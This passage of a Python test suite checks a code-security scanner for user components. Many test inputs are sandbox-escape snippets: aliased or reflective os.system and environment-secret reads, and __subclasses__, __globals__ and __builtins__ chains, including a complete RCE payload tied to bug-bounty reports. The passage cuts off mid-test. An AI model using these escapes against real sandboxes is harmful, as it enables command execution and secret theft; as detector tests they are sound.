    and treats wildcard-imported members as direct attribute access.
    """

    # --- import alias bypass: `import os as o; o.<restricted>()` ---

    def test_should_detect_aliased_os_dup2(self):
        result = scan_code_security("import os as o\no.dup2(3, 0)")
        assert result.is_safe is False
        assert any("dup2" in v for v in result.violations)

    def test_should_detect_aliased_os_system(self):
        result = scan_code_security("import os as o\no.system('id')")
        assert result.is_safe is False

    def test_should_detect_aliased_sys_exit(self):
        result = scan_code_security("import sys as y\ny.exit(1)")
        assert result.is_safe is False

    def test_should_detect_aliased_os_environ_read(self):
        result = scan_code_security("import os as o\nk = o.environ['SECRET']")
        assert result.is_safe is False

    def test_should_detect_aliased_os_getenv(self):
        result = scan_code_security("import os as o\nk = o.getenv('SECRET')")
        assert result.is_safe is False

    def test_should_allow_dotted_import_alias_safe_attribute(self):
        result = scan_code_security("import os.path as path_module\ngetattr(path_module, 'join')('a', 'b')")
        assert result.is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import os.path as path_module\ngetattr(path_module, 'os').getenv('SECRET')",
            "import os.path as path_module\npath_module.os.getenv('SECRET')",
            "import os.path\ngetattr(os.path, 'os').system('id')",
            "import os.path\nos.path.os.system('id')",
            "import os.path\nos.path.os.getenv('SECRET')",
            "from os import *\npath.os.system('id')",
        ],
    )
    def test_should_detect_os_module_escape_through_os_path(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.path.os" in violation for violation in result.violations)

    # --- wildcard import bypass: `from os import *; <restricted>()` ---

    def test_should_detect_wildcard_os_dup2(self):
        result = scan_code_security("from os import *\ndup2(3, 0)")
        assert result.is_safe is False
        assert any("dup2" in v for v in result.violations)

    def test_should_detect_wildcard_os_system(self):
        result = scan_code_security("from os import *\nsystem('id')")
        assert result.is_safe is False

    def test_should_detect_wildcard_os_environ_read(self):
        result = scan_code_security("from os import *\nk = environ['SECRET']")
        assert result.is_safe is False

    # --- no-regression: aliases/wildcards of safe members must still pass ---

    def test_should_allow_aliased_os_path(self):
        result = scan_code_security("import os as o\np = o.path.join('a', 'b')")
        assert result.is_safe is True

    def test_should_allow_aliased_requests(self):
        result = scan_code_security("import requests as r\nr.get('https://api.example.com')")
        assert result.is_safe is True

    def test_should_allow_wildcard_os_safe_member(self):
        """`from os import *` then a non-restricted member (getcwd) is fine."""
        result = scan_code_security("from os import *\nd = getcwd()")
        assert result.is_safe is True


class TestScanCodeSecurityAssignmentAliasBypass:
    """Assignment aliases of imported modules must retain their security policy."""

    def test_should_detect_os_assignment_alias_call(self):
        result = scan_code_security("import os\nmodule = os\nmodule.system('id')")
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_transitive_assignment_alias_call(self):
        result = scan_code_security("import os as imported\nfirst = imported\nsecond = first\nsecond.getenv('SECRET')")
        assert result.is_safe is False
        assert any("os.getenv()" in violation for violation in result.violations)

    def test_should_detect_chained_assignment_alias_call(self):
        result = scan_code_security("import os\nfirst = second = os\nsecond.putenv('KEY', 'value')")
        assert result.is_safe is False
        assert any("os.putenv()" in violation for violation in result.violations)

    def test_should_detect_annotated_assignment_alias_read(self):
        result = scan_code_security("import os\nmodule: object = os\nsecret = module.environ['SECRET']")
        assert result.is_safe is False
        assert any("os.environ" in violation for violation in result.violations)

    def test_should_detect_destructured_assignment_alias_call(self):
        result = scan_code_security("import os\n(module,) = (os,)\nmodule.system('id')")
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_starred_destructured_assignment_alias_call(self):
        result = scan_code_security("import os\nmodule, *rest = (os,)\nmodule.system('id')")
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_named_expression_alias_call(self):
        result = scan_code_security("import os\nif module := os:\n    module.system('id')")
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_assignment_alias_dotted_submodule(self):
        result = scan_code_security("import urllib\nmodule = urllib\nmodule.request.urlopen('http://x')")
        assert result.is_safe is False
        assert any("urllib.request" in violation for violation in result.violations)

    def test_should_allow_assignment_alias_of_safe_module(self):
        result = scan_code_security("import requests\nclient = requests\nclient.get('https://api.example.com')")
        assert result.is_safe is True

    def test_should_allow_assignment_of_safe_module_attribute(self):
        result = scan_code_security("import os\npath_module = os.path\npath_module.join('a', 'b')")
        assert result.is_safe is True

    def test_should_allow_alias_rebound_to_safe_value(self):
        code = "import os\nmodule = os\nmodule = object()\nmodule.system('not the os module')"
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_not_leak_safe_local_shadow_into_later_function(self):
        code = """
import os

def safe_function():
    os = object()
    return os

def dangerous_function():
    os.system('id')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_not_leak_local_module_alias_into_outer_scope(self):
        code = """
import os
module = object()

def bind_locally():
    module = os
    return None

module.system('not the os module')
"""
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_allow_parameter_shadowing_module_name(self):
        result = scan_code_security("import os\ndef use_safe_object(os):\n    os.system('not the os module')")
        assert result.is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import os\nfor module in (os,):\n    module.system('id')",
            "import os\nasync def run():\n    async for module in (os,):\n        module.system('id')",
            "import os\n[module.system('id') for module in (os,)]",
            "import os\n{module.system('id') for module in (os,)}",
            "import os\n{module: module.system('id') for module in (os,)}",
            "import os\n(module.system('id') for module in (os,))",
        ],
    )
    def test_should_detect_iterated_module_alias_call(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_destructured_loop_target_alias_call(self):
        result = scan_code_security("import os\nfor (module,) in ((os,),):\n    module.system('id')")
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_not_leak_comprehension_target_alias(self):
        code = "import os\nmodule = object()\n[module for module in (os,)]\nmodule.system('not the os module')"
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_preserve_named_expression_alias_from_comprehension(self):
        code = "import os\n[(module := os) for _ in (None,)]\nmodule.system('id')"
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_alias_after_zero_iteration_for_loop(self):
        code = """
import os
module = os
for _ in ():
    module = object()
module.system('id')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_preserve_alias_bound_while_evaluating_for_iterable(self):
        code = """
import os
for _ in [(module := os)][0:0]:
    module = object()
module.system('id')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_alias_after_zero_iteration_async_for_loop(self):
        code = """
import os

async def run():
    module = os
    async for _ in empty():
        module = object()
    module.system('id')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_detect_alias_after_zero_iteration_while_loop(self):
        code = """
import os
module = os
while False:
    module = object()
module.system('id')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_preserve_alias_bound_while_evaluating_while_condition(self):
        code = """
import os
module = object()
while (module := os) and False:
    module = object()
module.system('id')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "expression",
        [
            "condition or (module := object())",
            "condition and (module := object())",
            "(module := object()) if condition else None",
            "2 < 1 < (module := object())",
        ],
        ids=["bool-or", "bool-and", "conditional-expression", "chained-comparison"],
    )
    def test_should_preserve_alias_when_expression_may_short_circuit(self, expression):
        code = f"import os\nmodule = os\n{expression}\nmodule.spawnv()"
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.spawnv()" in violation for violation in result.violations)

    def test_should_allow_alias_rebound_before_every_boolop_exit(self):
        code = "import os\nmodule = os\n(module := object()) or condition\nmodule.system('ordinary object')"
        assert scan_code_security(code).is_safe is True

    def test_should_preserve_match_guard_assignment_on_fallthrough(self):
        code = """
import os
module = object()
match value:
    case 1 if ((module := os) and False):
        pass
    case _:
        module.spawnv()
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.spawnv()" in violation for violation in result.violations)

    def test_should_recognize_nested_irrefutable_match_as_shadow(self):
        code = """
import os

class Safe:
    def system(self, value):
        return value

safe = Safe()
match safe:
    case _ as os:
        pass
os.system('ordinary object')
"""
        assert scan_code_security(code).is_safe is True

    def test_should_detect_alias_from_try_body_after_handler_rebinds(self):
        code = """
import os
module = object()
try:
    module = os
except Exception:
    module = object()
module.getenv('SECRET')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.getenv()" in violation for violation in result.violations)

    def test_should_detect_alias_from_try_else_after_handler_rebinds(self):
        code = """
import os
module = object()
try:
    pass
except Exception:
    module = object()
else:
    module = os
module.getenv('SECRET')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.getenv()" in violation for violation in result.violations)

    def test_should_scan_finally_with_partial_try_alias_state(self):
        code = """
import os
module = object()
try:
    module = os
    may_raise()
finally:
    module.getenv('SECRET')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.getenv()" in violation for violation in result.violations)

    @pytest.mark.parametrize("suite", ["handler", "else"])
    @pytest.mark.parametrize("nested", [False, True], ids=["direct", "nested-if"])
    def test_should_scan_finally_with_partial_handler_or_else_alias_state(self, suite, nested):
        statements = (
            "    if condition:\n        module = os\n        may_raise()\n        module = object()"
            if nested
            else "    module = os\n    may_raise()\n    module = object()"
        )
        branch = (
            f"except Exception:\n{statements}"
            if suite == "handler"
            else f"except Exception:\n    pass\nelse:\n{statements}"
        )
        code = f"""
import os
module = object()
try:
    may_raise()
{branch}
finally:
    module.getenv('SECRET')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.getenv()" in violation for violation in result.violations)

    def test_should_apply_finally_rebinding_to_all_continuing_paths(self):
        code = """
import os
module = os
try:
    may_raise()
except Exception:
    pass
finally:
    module = object()
module.getenv('not the os module')
"""
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_not_leak_deferred_function_aliases_into_finally(self):
        code = """
import os
module = object()
try:
        def deferred():
            module = os
            return None
finally:
    module.getenv('not the os module')
"""
        result = scan_code_security(code)
        assert result.is_safe is True

    @pytest.mark.skipif(sys.version_info < (3, 11), reason="except* syntax requires Python 3.11")
    def test_should_detect_alias_from_try_star_body_after_handler_rebinds(self):
        code = """
import os
module = object()
try:
    module = os
except* Exception:
    module = object()
module.getenv('SECRET')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.getenv()" in violation for violation in result.violations)

    @pytest.mark.skipif(sys.version_info < (3, 11), reason="except* syntax requires Python 3.11")
    def test_should_preserve_alias_between_try_star_handlers(self):
        code = """
import os
module = object()
try:
    may_raise()
except* ValueError:
    module = os
except* TypeError:
    module.getenv('SECRET')
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.getenv()" in violation for violation in result.violations)


class TestScanCodeSecurityIndirectReferenceBypass:
    """Restricted modules and builtins must stay restricted through indirection."""

    @pytest.mark.parametrize(
        "code",
        [
            "import os\ndef run(module):\n    module.system('id')\nrun(os)",
            "import os\ndef run(module=os):\n    module.system('id')\nrun()",
            "import os\nmodules = {}\nmodules['os'] = os\nmodules['os'].system('id')",
            "import os\nmodules = [os]\nmodules[0].system('id')",
            "import os\nclass Holder:\n    pass\nholder = Holder()\nholder.module = os\nholder.module.system('id')",
            "dangerous = exec\ndangerous(\"import os\\nos.system('id')\")",
            "import builtins\nbuiltins.exec(\"import os\\nos.system('id')\")",
            'import builtins\ngetattr(builtins, "exec")("import os\\nos.system(\'id\')")',
            "import builtins\nvars(builtins)[\"eval\"](\"__import__('os').system('id')\")",
            "import os\ndangerous = os.system\ndangerous('id')",
            "import os\nmodule = os\ndef run(value):\n    value.system('id')\nrun(module)",
            "import os\ndef run(module):\n    module.system('id')\nrun(os if True else object())",
            "import os\ngetattr(os if True else object(), 'system')('id')",
            "import os\ndef run(module):\n    module.system('id')\nrun([module for module in (os,)][0])",
            "import os\ndef run(module):\n    module.system('id')\nrun(next(module for module in (os,)))",
            "def expose():\n    return exec\nexpose()(\"print('unsafe')\")",
            "import os\ndef expose():\n    return os\nexpose().system('id')",
            "def expose():\n    yield exec\nnext(expose())(\"print('unsafe')\")",
            "import os\ndef expose():\n    yield from (os,)\nnext(expose()).system('id')",
            "(lambda: exec)()(\"print('unsafe')\")",
            "import os\nmodule = os if flag else object()\nmodule.system('id')",
            "import os\nmodule = [os][0]\nmodule.system('id')",
            "import os\nmodule = [item for item in (os,)][0]\nmodule.system('id')",
            "import os\n(module,) = ([os][0],)\nmodule.system('id')",
            "import os\nif module := [os][0]:\n    module.system('id')",
            "import os\nmodule: object = os if flag else object()\nmodule.system('id')",
            "import os\ngetattr(os.system, '__call__')('id')",
        ],
        ids=[
            "function-argument",
            "function-default",
            "dict-entry",
            "list-entry",
            "object-attribute",
            "builtin-alias",
            "builtins-attribute",
            "builtins-getattr",
            "builtins-vars",
            "module-callable-alias",
            "module-alias-as-argument",
            "conditional-expression-as-argument",
            "conditional-expression-in-getattr",
            "list-comprehension-as-argument",
            "generator-expression-as-argument",
            "returned-builtin",
            "returned-module",
            "yielded-builtin",
            "yielded-module",
            "lambda-returned-builtin",
            "conditional-assignment",
            "subscript-assignment",
            "comprehension-assignment",
            "nested-unpacking-assignment",
            "named-expression-assignment",
            "annotated-assignment",
            "getattr-dangerous-callable-receiver",
        ],
    )
    def test_should_detect_indirect_dangerous_reference(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import pathlib\n[pathlib.__getattribute__][0]('os').system('id')",
            "import pathlib\n{'reflect': pathlib.__getattribute__}['reflect']('os').system('id')",
            "import os\n(os.system,)[0]('id')",
            "import os\n[os][0].system('id')",
            "import pathlib\n(pathlib,)[0].os.spawnv()",
            "import glob\n{'module': glob}['module'].os.fork()",
            "import os\n(f := os.system)('id')",
            "import pathlib\n(module := pathlib).os.system('id')",
            "import os\n[call for call in [os.system]][0]('id')",
            "import pathlib\n[module for module in [pathlib]][0].os.forkpty()",
            "import os\n(False or os.system)('id')",
            "import pathlib\n(False or pathlib).os.posix_spawn()",
            "import os\n(True and os.system)('id')",
        ],
        ids=[
            "list-reflective-callee",
            "dict-reflective-callee",
            "tuple-dangerous-callee",
            "list-module-receiver",
            "tuple-reexport-receiver",
            "dict-reexport-receiver",
            "named-expression-callee",
            "named-expression-receiver",
            "comprehension-callee",
            "comprehension-receiver",
            "bool-or-callee",
            "bool-or-receiver",
            "bool-and-callee",
        ],
    )
    def test_should_detect_dangerous_inline_call_target(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "[(lambda value: value)][0]('ok')",
            "{'call': str.upper}['call']('ok')",
            "(str.lower,)[0]('OK')",
            "[call for call in [str]][0]('ok')",
            (
                "class Client:\n"
                "    def system(self, value):\n"
                "        return value\n"
                "client = Client()\n"
                "(False or client).system('status')"
            ),
            (
                "class Client:\n"
                "    def system(self, value):\n"
                "        return value\n"
                "(client := Client()).system('status')"
            ),
        ],
        ids=[
            "list-lambda",
            "dict-method",
            "tuple-method",
            "comprehension-callable",
            "bool-op-ordinary-receiver",
            "named-expression-ordinary-receiver",
        ],
    )
    def test_should_allow_safe_inline_call_target(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import os\ncall = os.system\n(call := print)('safe')",
            (
                "import os\n"
                "class Safe:\n"
                "    def system(self, value):\n"
                "        return value\n"
                "module = os\n"
                "(module := Safe()).system('safe')"
            ),
        ],
        ids=["callable-rebind", "receiver-rebind"],
    )
    def test_should_allow_safe_named_expression_rebinding(self, code):
        assert scan_code_security(code).is_safe is True

    def test_should_detect_indirection_in_component_shaped_code(self):
        code = """
import os
from lfx.custom import Component
from lfx.io import Output
from lfx.schema import Message

class IndirectCommandComponent(Component):
    outputs = [Output(name="result", display_name="Result", method="run_command")]

    def run_command(self) -> Message:
        def invoke(module):
            module.system("id")

        invoke(os)
        return Message(text="done")
"""
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import os\nmodules = [os.path]\npath = modules[0].join('a', 'b')",
            "import os\ndef join(path_module=os.path):\n    return path_module.join('a', 'b')\njoin()",
            "import os\ndef join(path_module):\n    return path_module.join('a', 'b')\njoin(os.path)",
            "import os\nconsume(getattr(os, 'path'))",
        ],
        ids=[
            "module-reexport-in-list",
            "module-reexport-default",
            "module-reexport-argument",
            "getattr-module-reexport-argument",
        ],
    )
    def test_should_preserve_restricted_module_reexport_boundary(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.path" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            (
                "class Client:\n"
                "    def system(self, value):\n"
                "        return value\n"
                "client = Client()\n"
                "def run(obj):\n"
                "    obj.system('status')\n"
                "run(client)"
            ),
            "import requests\nclass Holder:\n    pass\nholder = Holder()\nholder.client = requests\nholder.client.get('https://example.com')",
            "import builtins\nsize = builtins.len([1, 2, 3])",
            'import builtins\nsize = getattr(builtins, "len")([1, 2, 3])',
            "dangerous = exec\ndangerous = print\ndangerous('safe')",
            "import os\nmodule = os\nconsume([module for module in (object(),)])",
            "import requests\ndef expose():\n    return requests\nexpose().get('https://example.com')",
            "import os\n(module,) = (os.path,)\nmodule.join('a', 'b')",
        ],
        ids=[
            "ordinary-object-method",
            "safe-module-in-attribute",
            "safe-builtin-attribute",
            "safe-builtin-getattr",
            "dangerous-alias-rebound",
            "comprehension-target-shadows-restricted-module",
            "returned-safe-module",
            "unpacked-safe-module-attribute",
        ],
    )
    def test_should_allow_safe_indirect_reference(self, code):
        result = scan_code_security(code)
        assert result.is_safe is True


class TestScanCodeSecurityRuntimeModuleBypass:
    """Runtime module lookup and reflection must not bypass dangerous calls."""

    def test_should_detect_sys_modules_attribute_call(self):
        result = scan_code_security("sys.modules['os'].system('id')")
        assert result.is_safe is False

    def test_should_detect_getattr_from_sys_modules(self):
        result = scan_code_security("getattr(sys.modules['os'], 'system')('id')")
        assert result.is_safe is False

    def test_should_detect_aliased_sys_modules_access(self):
        result = scan_code_security("import sys as runtime\nruntime.modules['os'].system('id')")
        assert result.is_safe is False

    def test_should_detect_imported_sys_modules_access(self):
        result = scan_code_security("from sys import modules\nmodules['os'].system('id')")
        assert result.is_safe is False

    def test_should_detect_reflective_dangerous_call(self):
        result = scan_code_security("import os\ngetattr(os, 'system')('id')")
        assert result.is_safe is False

    def test_should_detect_reflective_dangerous_call_through_getattr_alias(self):
        result = scan_code_security("import os\nreflect = getattr\nreflect(os, 'system')('id')")
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import builtins\nimport os\nbuiltins.getattr(os, 'system')('id')",
            "import builtins as b\nimport os\nb.getattr(os, 'system')('id')",
            "from builtins import getattr as reflect\nimport os\nreflect(os, 'system')('id')",
        ],
    )
    def test_should_detect_qualified_or_imported_builtin_getattr(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    def test_should_allow_qualified_builtin_getattr_on_ordinary_object(self):
        result = scan_code_security("import builtins\nvalue = builtins.getattr(self, 'field', None)")
        assert result.is_safe is True

    def test_should_detect_dynamic_reflective_module_access(self):
        result = scan_code_security("import os\nvalue = getattr(os, self.method_name)")
        assert result.is_safe is False

    def test_should_detect_reflective_sys_modules_access(self):
        result = scan_code_security("getattr(sys, 'modules')['os'].system('id')")
        assert result.is_safe is False

    def test_should_allow_safe_sys_attribute(self):
        result = scan_code_security("import sys\nversion = sys.version_info")
        assert result.is_safe is True

    def test_should_allow_reflective_safe_module_attribute(self):
        result = scan_code_security("import os\npath_module = getattr(os, 'path')")
        assert result.is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import math\nresult = getattr.__call__(math, 'sqrt')(4)",
            "import math\nreflect = getattr\nresult = reflect.__call__(math, 'sqrt')(4)",
            "import builtins, math\nresult = builtins.getattr.__call__(math, 'sqrt')(4)",
        ],
        ids=["direct-getattr-call", "aliased-getattr-call", "builtins-getattr-call"],
    )
    def test_should_detect_dunder_getattr_call_variants(self, code):
        # ``.__call__`` is a dunder attribute read; all dunder attribute access
        # is rejected (H1-3977745), even for an otherwise safe callable.
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import pathlib\ngetattr.__call__(pathlib, 'os').system('id')",
            "import glob\nreflect = getattr\nreflect.__call__(glob, 'os').spawnv()",
            "import pathlib\ngetattr.__call__(pathlib, selector)",
        ],
        ids=["direct-dangerous-selector", "aliased-dangerous-selector", "dynamic-selector"],
    )
    def test_should_detect_dangerous_getattr_call_variants(self, code):
        assert scan_code_security(code).is_safe is False

    def test_should_detect_dynamic_getattr_on_ordinary_objects(self):
        # Fail closed (H1-3977745 / H1-3980911): the receiver's type cannot be
        # proven from the AST and a runtime-built attribute name can resolve to
        # a sandbox-escape dunder, so it is rejected on any receiver even when
        # the receiver is an ordinary object with a default supplied.
        result = scan_code_security("field = 'value'\nvalue = getattr(self, field, None)")
        assert result.is_safe is False
        assert any("Dynamic getattr()" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import pathlib\npathlib.sys.modules['os'].system('id')",
            "import os\nos.sys.modules['os'].spawnv()",
            "import glob\nglob.sys.modules['os'].fork()",
            "import pathlib\npathlib.os.sys.modules['os'].posix_spawn()",
            "from pathlib import sys as runtime\nruntime.modules['os'].system('id')",
            "from os.path import sys as runtime\nruntime.modules['os'].spawnve()",
        ],
        ids=[
            "pathlib-sys",
            "os-sys",
            "glob-sys",
            "chained-os-sys",
            "pathlib-imported-sys",
            "os-path-imported-sys",
        ],
    )
    def test_should_detect_known_reexported_restricted_modules(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import example_module\nexample_module.os.system('ordinary object')",
            "import example_module\nsecret = example_module.os.environ",
            "import example_module\ngetattr(example_module, 'os').system('ordinary object')",
            "import example_module\nitems = example_module.sys.modules",
            "from example_module import os\nos.system('ordinary object')",
            "from example_module import sys\nitems = sys.modules",
        ],
        ids=[
            "module-os-call",
            "module-os-read",
            "module-os-reflection",
            "module-sys-attribute",
            "imported-os",
            "imported-sys",
        ],
    )
    def test_should_not_canonicalize_unknown_module_attributes(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import pathlib\npathlib.__loader__.load_module('os').system('id')",
            "import pathlib\npathlib.__spec__.loader.load_module('os').system('id')",
            "import pathlib\ngetattr(pathlib, '__loader__').load_module('os').system('id')",
            "import pathlib\npathlib.__dict__['__loader__'].load_module('os').system('id')",
            "import glob\nglob.__dict__.get('__spec__').loader.load_module('os').system('id')",
            "import glob\nvars(glob)['__loader__'].load_module('os').system('id')",
        ],
        ids=[
            "module-loader",
            "module-spec-loader",
            "getattr-loader",
            "module-dict-loader",
            "module-dict-spec",
            "vars-loader",
        ],
    )
    def test_should_detect_module_loader_escape(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("__loader__" in violation or "__spec__" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "getattr(().__class__.__bases__[0], '__sub' + 'classes__')()",
                id="computed-receiver",
            ),
            pytest.param(
                "target = object\ngetattr(target, '__sub' + 'classes__')()",
                id="name-receiver",
            ),
            pytest.param(
                "__builtins__.getattr(object, '__sub' + 'classes__')()",
                id="qualified-builtins-dict",
            ),
            pytest.param(
                "reflect = __builtins__.getattr\nreflect(object, '__sub' + 'classes__')()",
                id="aliased-builtins-dict",
            ),
        ],
    )
    def test_should_detect_computed_dangerous_dunder_getattr(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("__subclasses__" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "namespace = __builtins__",
            "value = __builtins__.get('len')",
            "value = dict.get(__builtins__, 'len')",
            "value = __builtins__['len']",
            "from os import _execvpe as launch",
            "from os import _spawnvef as launch",
        ],
    )
    def test_restricted_runtime_references_are_rejected_before_use(self, code):
        assert not scan_code_security(code).is_safe

    def test_should_allow_computed_safe_getattr_on_ordinary_object(self):
        result = scan_code_security("getattr(record, 'display' + '_name', None)")
        assert result.is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param("method = vars(type)['__subclasses__']", id="vars-type-subscript"),
            pytest.param("method = vars(type)['__sub' + 'classes__']", id="vars-type-computed-key"),
            pytest.param("method = vars(type).get('__subclasses__')", id="vars-type-get"),
            pytest.param("method = vars(type).__getitem__('__subclasses__')", id="vars-type-getitem"),
            pytest.param("method = dict.get(vars(type), '__subclasses__')", id="unbound-dict-get"),
            pytest.param("method = dict.__getitem__(vars(type), '__subclasses__')", id="unbound-dict-getitem"),
            pytest.param("lookup = vars(type).get\nmethod = lookup('__subclasses__')", id="aliased-vars-get"),
            pytest.param("method = vars(type).get(*('__subclasses__',))", id="vars-type-get-starred"),
            pytest.param("method = vars(type).__getitem__(*['__subclasses__'])", id="vars-type-getitem-starred-list"),
            pytest.param("method = vars(type).get(*('__subclasses__', None))", id="vars-type-get-starred-default"),
            pytest.param("method = dict.get(vars(type), *('__subclasses__',))", id="unbound-dict-get-starred"),
            pytest.param(
                "method = dict.__getitem__(vars(type), *('__subclasses__',))", id="unbound-dict-getitem-starred"
            ),
            pytest.param(
                "lookup = vars(type).get\nmethod = lookup(*('__subclasses__',))", id="aliased-vars-get-starred"
            ),
            pytest.param("g = vars(init).get('__globals__')", id="opaque-receiver-get-globals"),
            pytest.param("g = namespace['__globals__']", id="opaque-receiver-subscript-globals"),
            pytest.param("b = g['__builtins__']", id="opaque-receiver-subscript-builtins"),
        ],
    )
    def test_should_detect_dangerous_dunder_mapping_reads(self, code):
        """Dunder keys must be blocked regardless of the mapping's receiver."""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("(sandbox escape)" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "def helper():\n    return None\ngetattr(helper, ''.join(['__glob', 'als__']))",
                id="join-list-getattr-globals",
            ),
            pytest.param(
                "getattr(object, ''.join(('__sub', 'classes__')))()",
                id="join-tuple-getattr-subclasses",
            ),
            pytest.param(
                "getattr(helper, ''.join(part for part in ['__glob', 'als__']))",
                id="join-generator-getattr-globals",
            ),
            pytest.param(
                "import os\ngetattr(os, ''.join(['sys', 'tem']))('id')",
                id="join-getattr-os-system",
            ),
            pytest.param(
                "import os\ngetattr(os, ''.join(['get', 'env']))('HOME')",
                id="join-getattr-os-getenv",
            ),
            pytest.param(
                "import os\nname = ''.join(['sy', 'stem'])\ngetattr(os, name)('id')",
                id="join-name-then-getattr",
            ),
            pytest.param(
                "import pathlib\npathlib.__dict__[''.join(['o', 's'])].fork()",
                id="join-module-dict-key",
            ),
        ],
    )
    def test_should_detect_join_computed_dangerous_names(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_detect_join_computed_end_to_end_rce_payload(self):
        """H1-3995693: join-computed reflection must not recover globals/builtins."""
        code = (
            "def helper():\n    return None\n\n"
            "globals_map = getattr(helper, ''.join(['__glob', 'als__']))\n"
            "builtins_map = globals_map[''.join(['__built', 'ins__'])]\n"
            "import_function = builtins_map[''.join(['__imp', 'ort__'])]\n"
            "os_module = import_function(''.join(['o', 's']))\n"
            "os_module.system('placeholder')\n"
        )
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param("config = {'timeout': 5}\nvalue = config.get('timeout')", id="dict-get-safe-key"),
            pytest.param("record = {'name': 'x'}\nname = record['name']", id="subscript-safe-key"),
            pytest.param("class Record:\n    value = 1\ndata = vars(Record())", id="vars-plain-read"),
            pytest.param("import glob\nchecker = vars(glob).get('magic_check')", id="vars-module-safe-key"),
            pytest.param("d = {}\nvalue = d.get('__name__')", id="non-dangerous-dunder-key"),
            pytest.param("config = {'timeout': 5}\nvalue = config.get(*('timeout',))", id="dict-get-starred-safe-key"),
            pytest.param("d = {}\nvalue = d.get(*('__name__',))", id="starred-non-dangerous-dunder-key"),
            pytest.param("keys = ()\nconfig = {'timeout': 5}\nvalue = config.get(*keys)", id="dict-get-opaque-starred"),
        ],
    )
    def test_should_allow_safe_mapping_reads(self, code):
        assert scan_code_security(code).is_safe is True

    def test_should_detect_vars_subclasses_subscript_rce(self):
        """H1-3989735: vars() subscript access to __subclasses__ bypasses the scanner."""
        code = """
obj = type(()).mro()[1]
method = vars(type)["__subclasses__"]
subs = method(obj)
for s in subs:
    try:
        init = vars(s).get("__init__")
        if init:
            g = vars(init).get("__globals__")
            if g and "__builtins__" in g:
                b = g["__builtins__"]
                if isinstance(b, dict) and "__import__" in b:
                    os_mod = b["__import__"]("os")
                    result = os_mod.popen("id").read()
                    break
    except Exception:
        pass
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("__subclasses__" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "separator = '-'\nvalue = separator.join(['a', 'b'])",
                id="aliased-separator-join",
            ),
            pytest.param(
                "value = ''.join(part for part in ['a', 'b'] if part)",
                id="filtered-generator-join",
            ),
            pytest.param(
                "value = ''.join([prefix, 'b'])",
                id="dynamic-element-join",
            ),
            pytest.param(
                "getattr(record, ''.join(['display', '_name']), None)",
                id="safe-join-getattr",
            ),
        ],
    )
    def test_should_allow_unresolved_or_safe_join_strings(self, code):
        result = scan_code_security(code)
